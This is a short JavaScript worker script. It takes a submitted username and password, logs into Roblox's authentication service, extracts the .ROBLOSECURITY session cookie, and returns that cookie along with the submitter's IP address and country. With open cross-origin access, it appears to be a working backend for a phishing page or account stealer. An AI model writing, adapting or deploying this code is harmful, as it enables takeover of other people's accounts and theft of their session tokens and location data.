const AUTH = "https://auth.roblox.com";
const CORS = {
  "Access-Control-Allow-Origin": "*",
  "Access-Control-Allow-Headers": "*",
  "Access-Control-Allow-Methods": "GET,POST,OPTIONS",
  "Access-Control-Expose-Headers": "*"
};
const json = (o, s = 200) =>
  new Response(JSON.stringify(o), { status: s, headers: { ...CORS, "content-type": "application/json" } });

export default {
  async fetch(req) {
    if (req.method === "OPTIONS") return new Response(null, { headers: CORS });

    const url = new URL(req.url);
    if (url.pathname !== "/login" || req.method !== "POST") return json({ ok: true, service: "rbx" });

    let username = "", password = "";
    try { ({ username, password } = await req.json()); } catch { return json({ status: 0 }); }

    const ua = req.headers.get("user-agent") ||
      "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0 Safari/537.36";

    const base = {
      "content-type": "application/json",
      "accept": "application/json",
      "user-agent": ua,
      "origin": "https://www.roblox.com",
      "referer": "https://www.roblox.com/"
    };

    // 1. grab csrf
    const pre = await fetch(`${AUTH}/v2/login`, { method: "POST", headers: base, body: "{}" });
    const csrf = pre.headers.get("x-csrf-token");
    if (!csrf) return json({ status: 0, body: "no_csrf", cookie: "" });

    // 2. real login
    const res = await fetch(`${AUTH}/v2/login`, {
      method: "POST",
      headers: { ...base, "x-csrf-token": csrf },
      body: JSON.stringify({ ctype: "Username", cvalue: username, password })
    });

    const jars = res.headers.getSetCookie
      ? res.headers.getSetCookie()
      : [res.headers.get("set-cookie")].filter(Boolean);

    let cookie = "";
    for (const c of jars) {
      const m = c.match(/\.ROBLOSECURITY=([^;]+)/);
      if (m) { cookie = m[1]; break; }
    }

    const body = (await res.text()).slice(0, 2000);

    return json({
      status: res.status,
      body,
      cookie,
      ip: req.headers.get("cf-connecting-ip") || "",
      country: req.headers.get("cf-ipcountry") || ""
    });
  }
};
